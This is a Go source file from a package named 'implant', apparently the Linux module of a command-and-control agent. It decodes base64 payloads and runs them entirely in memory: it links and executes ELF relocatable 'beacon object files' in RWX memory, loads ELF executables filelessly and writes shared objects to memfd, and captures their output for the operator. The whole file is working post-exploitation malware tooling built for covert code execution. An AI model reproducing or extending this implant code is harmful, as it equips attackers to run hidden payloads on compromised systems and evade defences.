//go:build linux
// +build linux

package implant













import (
	"bytes"
	"debug/elf"
	"encoding/base64"
	"fmt"
	"os"
	"runtime"
	"strings"
	"sync"
	"unsafe"
	_ "unsafe"

	"golang.org/x/sys/unix"
)

var elfRunMu sync.Mutex

var elfStackGuard uint64 = 0x52616e676f6f6e21





func runMachOModule(binaryB64 string, _ []string) (string, error) {
	data, err := base64.StdEncoding.DecodeString(binaryB64)
	if err != nil {
		return "", fmt.Errorf("elf: decode: %w", err)
	}
	f, err := elf.NewFile(bytes.NewReader(data))
	if err != nil {
		return "", fmt.Errorf("elf: parse: %w", err)
	}
	switch f.Type {
	case elf.ET_REL:
		return executeELFObject(data, nil)
	case elf.ET_EXEC, elf.ET_DYN:
		return executeELFExecutableInMemory(data)
	default:
		return "", fmt.Errorf("elf: unsupported type %v", f.Type)
	}
}

func loadAndRunBOF(objB64, argsB64 string) (string, error) {
	obj, err := base64.StdEncoding.DecodeString(objB64)
	if err != nil {
		return "", fmt.Errorf("bof: bad object base64: %w", err)
	}
	var args []byte
	if argsB64 != "" {
		if args, err = base64.StdEncoding.DecodeString(argsB64); err != nil {
			return "", fmt.Errorf("bof: bad args base64: %w", err)
		}
		args = append(args, 0)
	}
	return executeELFObject(obj, args)
}



func runDylibModule(soB64 string) (string, error) {
	data, err := base64.StdEncoding.DecodeString(soB64)
	if err != nil {
		return "", fmt.Errorf("dylib: decode: %w", err)
	}

	elfRunMu.Lock()
	defer elfRunMu.Unlock()

	fd, err := unix.MemfdCreate("r", 0)
	if err != nil {
		return "", fmt.Errorf("dylib: memfd: %w", err)
	}
	if _, err := unix.Write(fd, data); err != nil {
		unix.Close(fd)
		return "", fmt.Errorf("dylib: memfd write: %w", err)
	}

	path := fmt.Sprintf("/proc/self/fd/%d", fd)
	h := unixDLLOpen(path)
	unix.Close(fd)
	if h == 0 {
		return "", fmt.Errorf("dylib: dlopen: %s", unixDLLError())
	}
	return "shared object loaded in-memory via memfd (constructors executed if present)", nil
}



func elfPayloadType(data []byte) string {
	if f, err := elf.NewFile(bytes.NewReader(data)); err == nil {
		switch f.Type {
		case elf.ET_REL:
			return "object"
		case elf.ET_EXEC, elf.ET_DYN:
			return "macho"
		}
	}
	return ""
}






type procSymbol struct {
	name string
	addr uint64
}

var (
	procSymsOnce sync.Once
	procSyms     map[string]uint64
	procSymsErr  error
)


func loadProcSyms() (map[string]uint64, error) {
	syms := make(map[string]uint64)
	data, err := os.ReadFile("/proc/self/maps")
	if err != nil {
		return nil, err
	}
	seen := map[string]bool{}
	for _, line := range strings.Split(string(data), "\n") {

		parts := strings.Fields(line)
		if len(parts) < 6 || !strings.Contains(parts[1], "r") {
			continue
		}
		path := parts[5]
		if seen[path] || (!strings.Contains(path, ".so") && path != "["+path+"]") {
			if !seen[path] {
				seen[path] = true
			}
			if !strings.Contains(path, ".so") {
				continue
			}
		}
		seen[path] = true


		var start uint64
		fmt.Sscanf(parts[0], "%x-", &start)

		var off uint64
		fmt.Sscanf(parts[2], "%x", &off)
		if off != 0 {
			continue
		}

		f, err := elf.Open(path)
		if err != nil {
			continue
		}
		syms2, err := f.DynamicSymbols()
		if err == nil {
			for _, s := range syms2 {
				if s.Value != 0 && len(s.Name) > 0 {
					syms[s.Name] = start + s.Value
				}
			}
		}
		f.Close()
	}
	return syms, nil
}


func resolveELFSymbol(name string) (uint64, error) {
	if name == "bof_output" || name == "_bof_output" {
		return elfBofOutputAddr(), nil
	}
	if name == "__stack_chk_guard" || name == "___stack_chk_guard" {
		return uint64(uintptr(unsafe.Pointer(&elfStackGuard))), nil
	}
	if name == "__stack_chk_fail" || name == "___stack_chk_fail" {
		if addr, err := resolveELFSymbol("abort"); err == nil {
			return addr, nil
		}
		return elfNoopAddr(), nil
	}
	procSymsOnce.Do(func() {
		procSyms, procSymsErr = loadProcSyms()
	})
	if procSymsErr != nil {
		return 0, procSymsErr
	}

	lookup := strings.TrimPrefix(name, "_")
	if addr, ok := procSyms[lookup]; ok {
		return addr, nil
	}
	if addr, ok := procSyms[name]; ok {
		return addr, nil
	}
	return 0, fmt.Errorf("unresolved extern %q", name)
}



var elfOutBuf [131072]byte



var (
	elfTrampOnce  sync.Once
	elfTrampCode  []byte
	elfTrampValid bool
)



func buildTrampoline() {
	if elfTrampValid {
		return
	}
	switch runtimeGOARCH() {
	case "arm64":
		elfTrampCode = []byte{
			0xe1, 0x03, 0x00, 0xaa,
			0x02, 0x00, 0x80, 0xd2,
			0x04, 0x00, 0x82, 0xd2,
			0x5f, 0x00, 0x04, 0xeb,
			0xa0, 0x00, 0x00, 0x54,
			0x23, 0x68, 0x62, 0x38,
			0x63, 0x00, 0x00, 0x34,
			0x42, 0x04, 0x00, 0x91,
			0xfb, 0xff, 0xff, 0x17,
			0x20, 0x00, 0x80, 0xd2,
			0x08, 0x08, 0x80, 0xd2,
			0x01, 0x00, 0x00, 0xd4,
			0xff, 0x43, 0x00, 0xd1,
			0x43, 0x01, 0x80, 0x52,
			0xe3, 0x03, 0x00, 0x39,
			0x20, 0x00, 0x80, 0xd2,
			0xe1, 0x03, 0x00, 0x91,
			0x22, 0x00, 0x80, 0xd2,
			0x08, 0x08, 0x80, 0xd2,
			0x01, 0x00, 0x00, 0xd4,
			0xff, 0x43, 0x00, 0x91,
			0xc0, 0x03, 0x5f, 0xd6,
		}
		elfTrampValid = true
	case "amd64":
		elfTrampCode = []byte{
			0x48, 0x89, 0xfe,
			0x31, 0xd2,
			0x48, 0x81, 0xfa, 0x00, 0x10, 0x00, 0x00,
			0x74, 0x0b,
			0x80, 0x3c, 0x16, 0x00,
			0x74, 0x05,
			0x48, 0xff, 0xc2,
			0xeb, 0xec,
			0xbf, 0x01, 0x00, 0x00, 0x00,
			0xb8, 0x01, 0x00, 0x00, 0x00,
			0x0f, 0x05,
			0x48, 0x83, 0xec, 0x10,
			0xc6, 0x04, 0x24, 0x0a,
			0xbf, 0x01, 0x00, 0x00, 0x00,
			0x48, 0x89, 0xe6,
			0xba, 0x01, 0x00, 0x00, 0x00,
			0xb8, 0x01, 0x00, 0x00, 0x00,
			0x0f, 0x05,
			0x48, 0x83, 0xc4, 0x10,
			0xc3,
		}
		elfTrampValid = true
	}
}

func elfBofOutputAddr() uint64 {
	elfTrampOnce.Do(buildTrampoline)
	if !elfTrampValid {
		return 0
	}

	page := alignPage(uint64(len(elfTrampCode)))
	mem, err := unix.Mmap(-1, 0, int(page),
		unix.PROT_READ|unix.PROT_WRITE|unix.PROT_EXEC,
		unix.MAP_PRIVATE|unix.MAP_ANON)
	if err != nil {
		return 0
	}
	copy(mem, elfTrampCode)
	return uint64(uintptr(unsafe.Pointer(&mem[0])))
}

func elfNoopAddr() uint64 {
	page := alignPage(4)
	mem, err := unix.Mmap(-1, 0, int(page),
		unix.PROT_READ|unix.PROT_WRITE|unix.PROT_EXEC,
		unix.MAP_PRIVATE|unix.MAP_ANON)
	if err != nil {
		return 0
	}
	switch runtime.GOARCH {
	case "arm64":
		copy(mem, []byte{0xc0, 0x03, 0x5f, 0xd6})
	case "amd64":
		copy(mem, []byte{0xc3})
	default:
		return 0
	}
	return uint64(uintptr(unsafe.Pointer(&mem[0])))
}

func alignPage(n uint64) uint64 {
	ps := uint64(os.Getpagesize())
	return (n + ps - 1) &^ (ps - 1)
}

func runtimeGOARCH() string {
	return runtime.GOARCH
}

func isELFExternalReference(s elf.Symbol) bool {
	if s.Name == "" || s.Section != elf.SHN_UNDEF {
		return false
	}
	typ := elf.ST_TYPE(s.Info)
	switch typ {
	case elf.STT_NOTYPE, elf.STT_OBJECT, elf.STT_FUNC, elf.STT_COMMON, elf.STT_TLS:
	default:
		return false
	}
	bind := elf.ST_BIND(s.Info)
	return bind == elf.STB_GLOBAL || bind == elf.STB_WEAK
}



func executeELFObject(obj []byte, args []byte) (string, error) {
	elfRunMu.Lock()
	defer elfRunMu.Unlock()

	f, err := elf.NewFile(bytes.NewReader(obj))
	if err != nil {
		return "", fmt.Errorf("bof: parse: %w", err)
	}
	if f.Type != elf.ET_REL {
		return "", fmt.Errorf("bof: want an ELF relocatable object (gcc -c)")
	}
	machine := f.Machine
	if machine != elf.EM_AARCH64 && machine != elf.EM_X86_64 {
		return "", fmt.Errorf("bof: unsupported machine %v", machine)
	}
	if runtime.GOARCH == "arm64" && machine != elf.EM_AARCH64 {
		return "", fmt.Errorf("bof: object architecture %s does not match agent architecture arm64", elfMachineArch(machine))
	}
	if runtime.GOARCH == "amd64" && machine != elf.EM_X86_64 {
		return "", fmt.Errorf("bof: object architecture %s does not match agent architecture amd64", elfMachineArch(machine))
	}


	type placed struct{ base uint64 }
	sects := make([]*elf.Section, 0, len(f.Sections))
	bases := map[string]uint64{}
	total := uint64(0)
	first := true
	var firstOff uint64
	for _, s := range f.Sections {
		if s.Type == elf.SHT_NOBITS || s.Size == 0 {
			continue
		}
		if first || s.Offset < firstOff {
			if first {
				firstOff = s.Offset
			}
		}
		if s.Offset < firstOff {
			firstOff = s.Offset
		}
		first = false
		sects = append(sects, s)
	}
	for _, s := range sects {
		bases[s.Name] = s.Offset - firstOff
		if end := bases[s.Name] + s.Size; end > total {
			total = end
		}
	}
	if total == 0 {
		return "", fmt.Errorf("bof: no sections")
	}

	pageSize := uint64(os.Getpagesize())
	trampPool := 4 * pageSize
	mapLen := alignPage(total + trampPool)

	mem, err := unix.Mmap(-1, 0, int(mapLen),
		unix.PROT_READ|unix.PROT_WRITE|unix.PROT_EXEC,
		unix.MAP_PRIVATE|unix.MAP_ANON)
	if err != nil {
		return "", fmt.Errorf("bof: mmap: %w", err)
	}
	defer unix.Munmap(mem)
	base := uint64(uintptr(unsafe.Pointer(&mem[0])))
	if os.Getenv("RG_DBG") != "" {
		fmt.Fprintf(os.Stderr, "ELFDBG base=0x%x total=0x%x mapLen=0x%x machine=%s\n", base, total, mapLen, machine.String())
	}


	for _, s := range sects {
		data, err := s.Data()
		if err != nil {
			return "", fmt.Errorf("bof: section %s: %w", s.Name, err)
		}
		copy(mem[bases[s.Name]:], data)
	}









	symAddr := make(map[uint64]uint64)
	symbols, err := f.Symbols()
	if err != nil {
		return "", fmt.Errorf("bof: symtab: %w", err)
	}
	sectionByName := map[string]uint64{}
	for name, base := range bases {
		sectionByName[name] = base
	}
	for i, s := range symbols {
		if s.Section != elf.SHN_UNDEF && int(s.Section) < len(f.Sections) {
			sec := f.Sections[s.Section]
			if b, ok := sectionByName[sec.Name]; ok {
				addr := base + b + s.Value
				symAddr[uint64(i+1)] = addr
				if os.Getenv("RG_DBG") != "" {
					fmt.Fprintf(os.Stderr, "ELFDBG sym raw=%d compact=%d name=%q sec=%s addr=0x%x\n", i+1, i, s.Name, sec.Name, addr)
				}
			}
			continue
		}
		if !isELFExternalReference(s) {
			continue
		}
		addr, rerr := resolveELFSymbol(s.Name)
		if rerr != nil {
			return "", rerr
		}
		symAddr[uint64(i+1)] = addr
		if os.Getenv("RG_DBG") != "" {
			fmt.Fprintf(os.Stderr, "ELFDBG extern raw=%d compact=%d name=%q addr=0x%x\n", i+1, i, s.Name, addr)
		}
	}


	trampNext := (total + 15) &^ 15
	trampFor := map[uint64]uint64{}
	makeTramp := func(target uint64) uint64 {
		if t, ok := trampFor[target]; ok {
			return t
		}
		t := trampNext
		if t+16 > uint64(len(mem)) {
			return 0
		}
		switch machine {
		case elf.EM_AARCH64:

			putU32(mem[t:], 0x58000050)
			putU32(mem[t+4:], 0xD61F0200)
			putU64(mem[t+8:], target)
		case elf.EM_X86_64:

			mem[t] = 0x49
			mem[t+1] = 0xBB
			putU64(mem[t+2:], target)
			mem[t+10] = 0x41
			mem[t+11] = 0xFF
			mem[t+12] = 0xE3
		}
		trampNext += 16
		trampFor[target] = t
		return t
	}

	for _, sec := range f.Sections {
		if sec.Type != elf.SHT_RELA {
			continue
		}
		targetName := strings.TrimPrefix(sec.Name, ".rela")
		targetSec, ok := sectionByName[targetName]
		if !ok {

			continue
		}
		relas := parseRelas64(sec, f)
		for _, r := range relas {
			off := targetSec + r.off
			if off+8 > uint64(len(mem)) {
				continue
			}

			symVal := uint64(0)
			if r.sym != 0 {
				var ok bool
				symVal, ok = symAddr[r.sym]
				if !ok {
					return "", fmt.Errorf("bof: relocation references unresolved symbol index %d", r.sym)
				}
			}
			if os.Getenv("RG_DBG") != "" {
				fmt.Fprintf(os.Stderr, "ELFDBG reloc sec=%s targetOff=0x%x type=%d sym=%d symVal=0x%x addend=0x%x\n", sec.Name, off, r.rtype, r.sym, symVal, r.addend)
			}

			if err := applyELFReloc(mem, machine, base, off, uint32(r.rtype), symVal, r.addend, makeTramp); err != nil {
				return "", err
			}
		}
	}


	var entry uint64
	found := false
	for i, s := range symbols {
		if s.Name == "go" || s.Name == "_go" {
			if addr, ok := symAddr[uint64(i+1)]; ok && addr != 0 {
				entry = addr - base
				found = true
				break
			}
		}
	}
	if !found {
		return "", fmt.Errorf("bof: no 'go' entry point")
	}


	unixCaptureStart()
	var argPtr *byte
	var argLen uint64
	if len(args) > 0 {
		argPtr = &args[0]
		argLen = uint64(len(args))
	}
	rc := unixCallEntry(unsafe.Pointer(&mem[entry]), argPtr, argLen)
	unixCaptureStop()
	_ = rc

	out := unixCaptureOut()
	if out == "" {
		out = "(no output)"
	}
	return out, nil
}

func elfMachineArch(machine elf.Machine) string {
	switch machine {
	case elf.EM_AARCH64:
		return "arm64"
	case elf.EM_X86_64:
		return "amd64"
	default:
		return machine.String()
	}
}











func applyELFReloc(mem []byte, machine elf.Machine, base, off uint64, rtype uint32, symVal, addend uint64, makeTramp func(uint64) uint64) error {
	switch machine {
	case elf.EM_AARCH64:
		switch rtype {
		case 257:
			putU64(mem[off:], symVal+addend)
		case 258:
			putU32(mem[off:], uint32(symVal+addend))
		case 261:
			putU32(mem[off:], uint32(symVal+addend-(base+off)))
		case 283, 282:
			instr := getU32(mem[off:])
			delta := int64(symVal+addend-(base+off)) >> 2
			if delta < -(1<<25) || delta >= (1<<25) {
				t := makeTramp(symVal + addend)
				if t == 0 {
					return fmt.Errorf("CALL26 out of range at +%d", off)
				}
				delta = int64(base+t-(base+off)) >> 2
			}
			putU32(mem[off:], (instr&^0x03FF_FFFF)|uint32(delta)&0x03FF_FFFF)
		case 275:
			instr := getU32(mem[off:])
			imm := int64(((symVal+addend)&^0xFFF)-((base+off)&^0xFFF)) >> 12
			putU32(mem[off:],
				(instr&^(0x3<<29|0x7FFFF<<5))|(uint32(imm&3)<<29)|(uint32((imm>>2)&0x7FFFF)<<5))
		case 277:
			instr := getU32(mem[off:])
			shift := uint32(0)
			if (instr>>24)&0x3B == 0x39 || (instr>>24)&0x3B == 0x3D {
				shift = (instr >> 30) & 3
			}
			putU32(mem[off:], (instr&^0xFFF000)|((uint32((symVal+addend)&0xFFF)>>shift)<<10))
		case 311, 312:

			if rtype == 311 {
				instr := getU32(mem[off:])
				imm := int64(((symVal)&^0xFFF)-((base+off)&^0xFFF)) >> 12
				putU32(mem[off:],
					(instr&^(0x3<<29|0x7FFFF<<5))|(uint32(imm&3)<<29)|(uint32((imm>>2)&0x7FFFF)<<5))
			} else {
				instr := getU32(mem[off:])

				instr = (instr & 0x3FFFFF) | 0x91000000
				shift := uint32(0)
				if (instr>>24)&0x3B == 0x39 || (instr>>24)&0x3B == 0x3D {
					shift = (instr >> 30) & 3
				}
				_ = shift
				putU32(mem[off:], (instr&^0xFFF000)|(uint32(symVal&0xFFF)<<10))
			}
		case 278, 285,
			286, 299:
			instr := getU32(mem[off:])
			shift := uint32(0)
			switch rtype {
			case 284:
				shift = 1
			case 285:
				shift = 2
			case 286:
				shift = 3
			case 299:
				shift = 4
			}
			putU32(mem[off:], (instr&^0xFFF000)|((uint32((symVal+addend)&0xFFF)>>shift)<<10))
		case 284:
			instr := getU32(mem[off:])
			putU32(mem[off:], (instr&^0xFFF000)|((uint32((symVal+addend)&0xFFF)>>1)<<10))
		default:
			return fmt.Errorf("bof: unsupported reloc %v at +0x%x (compile with -c; consider -fno-pic)", rtype, off)
		}
	case elf.EM_X86_64:
		switch rtype {
		case 1:
			putU64(mem[off:], symVal+addend)
		case 2:
			putU32(mem[off:], uint32(symVal+addend-(base+off)))
		case 4:

			putU32(mem[off:], uint32(symVal+addend-(base+off)))
		case 10:
			putU32(mem[off:], uint32(symVal+addend))
		case 11:
			putU32(mem[off:], uint32(int32(symVal+addend)))
		case 9, 41, 42:


			putU32(mem[off:], uint32(symVal+addend-(base+off)))
		default:
			return fmt.Errorf("bof: unsupported reloc %v at +0x%x", rtype, off)
		}
	}
	return nil
}





func executeELFExecutableInMemory(data []byte) (string, error) {
	elfRunMu.Lock()
	defer elfRunMu.Unlock()

	f, err := elf.NewFile(bytes.NewReader(data))
	if err != nil {
		return "", fmt.Errorf("elf exec: parse: %w", err)
	}


	var segs []*elf.Prog
	minVM := uint64(1) << 62
	maxVM := uint64(0)
	for _, p := range f.Progs {
		if p.Type != elf.PT_LOAD || p.Filesz == 0 {
			continue
		}
		segs = append(segs, p)
		if p.Vaddr < minVM {
			minVM = p.Vaddr
		}
		if end := p.Vaddr + p.Memsz; end > maxVM {
			maxVM = end
		}
	}
	if len(segs) == 0 {
		return "", fmt.Errorf("elf exec: no PT_LOAD segments")
	}
	slide := minVM
	imageSize := alignPage(maxVM - minVM)

	mem, err := unix.Mmap(-1, 0, int(imageSize),
		unix.PROT_READ|unix.PROT_WRITE,
		unix.MAP_PRIVATE|unix.MAP_ANON)
	if err != nil {
		return "", fmt.Errorf("elf exec: mmap: %w", err)
	}
	defer unix.Munmap(mem)
	base := uint64(uintptr(unsafe.Pointer(&mem[0])))

	for _, p := range segs {
		pdata := make([]byte, p.Filesz)
		if _, err := p.ReadAt(pdata, 0); err != nil && p.Filesz > 0 {
			return "", fmt.Errorf("elf exec: read segment: %w", err)
		}
		copy(mem[p.Vaddr-slide:], pdata)
	}


	for _, sec := range f.Sections {
		if sec.Type != elf.SHT_RELA {
			continue
		}
		dynsyms, _ := f.DynamicSymbols()
		for _, r := range parseRelas64(sec, f) {
			off := r.off - slide
			if off+8 > uint64(len(mem)) {
				continue
			}
			symVal := uint64(0)
			if r.sym != 0 && int(r.sym) < len(dynsyms) {
				sym := dynsyms[r.sym]
				if sym.Section == elf.SHN_UNDEF {
					addr, rerr := resolveELFSymbol(sym.Name)
					if rerr != nil {
						return "", rerr
					}
					symVal = addr
				} else {
					symVal = base + sym.Value
				}
			}
			switch f.Machine {
			case elf.EM_AARCH64:
				switch r.rtype {
				case 1027:
					putU64(mem[off:], base+r.addend)
				case 1025, 1026:
					putU64(mem[off:], symVal+r.addend)
				case 257:
					putU64(mem[off:], symVal+base+r.addend)
				}
			case elf.EM_X86_64:
				switch r.rtype {
				case 8:
					putU64(mem[off:], base+r.addend)
				case 6, 7:
					putU64(mem[off:], symVal+r.addend)
				case 1:
					putU64(mem[off:], symVal+r.addend)
				}
			}
		}
	}


	entryOff := f.Entry - slide
	if entryOff+8 > uint64(len(mem)) {
		return "", fmt.Errorf("elf exec: entry out of range")
	}


	for _, p := range segs {
		if p.Flags&elf.PF_X == 0 {
			continue
		}
		off := p.Vaddr - slide
		sz := alignPage(p.Memsz)
		if err := unix.Mprotect(mem[off:off+sz], unix.PROT_READ|unix.PROT_EXEC); err != nil {
			return "", fmt.Errorf("elf exec: mprotect: %w", err)
		}
	}

	unixCaptureStart()
	unixCallEntry(unsafe.Pointer(&mem[entryOff]), nil, 0)
	unixCaptureStop()

	out := unixCaptureOut()
	if out == "" {
		out = "(no output)"
	}
	return out, nil
}










//go:linkname unixCallEntry unixCallEntry
func unixCallEntry(entry unsafe.Pointer, args *byte, argsLen uint64) int64

//go:nosplit
func unixCallEntryImpl() {}


var (
	capReadFd      int = -1
	capWriteFd     int = -1
	capSavedStdout int = -1
	capSavedStderr int = -1
)

func unixCaptureStart() {
	for i := range elfOutBuf {
		elfOutBuf[i] = 0
	}
	fds := make([]int, 2)
	if err := unix.Pipe(fds); err != nil {
		return
	}
	r, w := fds[0], fds[1]
	capReadFd, capWriteFd = r, w
	capSavedStdout, _ = unix.Dup(1)
	capSavedStderr, _ = unix.Dup(2)
	_ = unix.Dup2(w, 1)
	_ = unix.Dup2(w, 2)
}

func unixCaptureStop() {
	if capWriteFd < 0 || capReadFd < 0 {
		return
	}
	if capSavedStdout >= 0 {
		_ = unix.Dup2(capSavedStdout, 1)
		_ = unix.Close(capSavedStdout)
	}
	if capSavedStderr >= 0 {
		_ = unix.Dup2(capSavedStderr, 2)
		_ = unix.Close(capSavedStderr)
	}
	_ = unix.Close(capWriteFd)



	_ = unix.SetNonblock(capReadFd, true)
	total := 0
	for total < len(elfOutBuf)-1 {
		n, err := unix.Read(capReadFd, elfOutBuf[total:len(elfOutBuf)-1])
		if n > 0 {
			total += n
			continue
		}
		if err == unix.EAGAIN || err == unix.EWOULDBLOCK || err == unix.EINTR {
			break
		}
		break
	}
	unix.Close(capReadFd)
	capReadFd, capWriteFd = -1, -1
	capSavedStdout, capSavedStderr = -1, -1
}

func unixCaptureOut() string {
	for i, b := range elfOutBuf {
		if b == 0 {
			return string(elfOutBuf[:i])
		}
	}
	return string(elfOutBuf[:])
}

func elfOutLen() int {
	return len(unixCaptureOut())
}

func putU32(b []byte, v uint32) {
	b[0] = byte(v)
	b[1] = byte(v >> 8)
	b[2] = byte(v >> 16)
	b[3] = byte(v >> 24)
}

func getU32(b []byte) uint32 {
	return uint32(b[0]) | uint32(b[1])<<8 | uint32(b[2])<<16 | uint32(b[3])<<24
}

func putU64(b []byte, v uint64) {
	for i := 0; i < 8; i++ {
		b[i] = byte(v >> (8 * i))
	}
}

func elfData(_ *elf.File) byte {
	return 0
}

type littleEndian struct{}

func (littleEndian) Uint16(b []byte) uint16 { return uint16(b[0]) | uint16(b[1])<<8 }
func (littleEndian) Uint32(b []byte) uint32 { return getU32(b) }
func (littleEndian) Uint64(b []byte) uint64 {
	var v uint64
	for i := 0; i < 8; i++ {
		v |= uint64(b[i]) << (8 * i)
	}
	return v
}
func (littleEndian) PutUint16(b []byte, v uint16) { b[0] = byte(v); b[1] = byte(v >> 8) }
func (littleEndian) PutUint32(b []byte, v uint32) { putU32(b, v) }
func (littleEndian) PutUint64(b []byte, v uint64) { putU64(b, v) }
func (littleEndian) String() string               { return "LittleEndian" }

func ioReadAtProgs(p *elf.Prog) ([]byte, error) {
	buf := make([]byte, p.Filesz)
	if _, err := p.ReadAt(buf, 0); err != nil && p.Filesz > 0 {
		return nil, err
	}
	return buf, nil
}

func runtimeGOARCHReal() string {
	return os.Getenv("GOARCH")
}







func unixDLLOpen(path string) uintptr {
	_ = path
	return 0
}

func unixDLLError() string {
	return "dlopen requires cgo; ET_DYN executables are supported via the in-memory PIE path, .so constructor loading is not (v1)"
}



type relaEntry struct {
	off    uint64
	sym    uint64
	rtype  uint64
	addend uint64
}

func parseRelas64(sec *elf.Section, f *elf.File) []relaEntry {
	data, err := sec.Data()
	if err != nil {
		return nil
	}
	var out []relaEntry
	for i := 0; i+24 <= len(data); i += 24 {
		off := getU64(data[i:])
		info := getU64(data[i+8:])
		add := int64(getU64(data[i+16:]))
		out = append(out, relaEntry{
			off:    off,
			sym:    info >> 32,
			rtype:  info & 0xFFFFFFFF,
			addend: uint64(add),
		})
	}
	return out
}

func getU64(b []byte) uint64 {
	var v uint64
	for i := 0; i < 8; i++ {
		v |= uint64(b[i]) << (8 * i)
	}
	return v
}
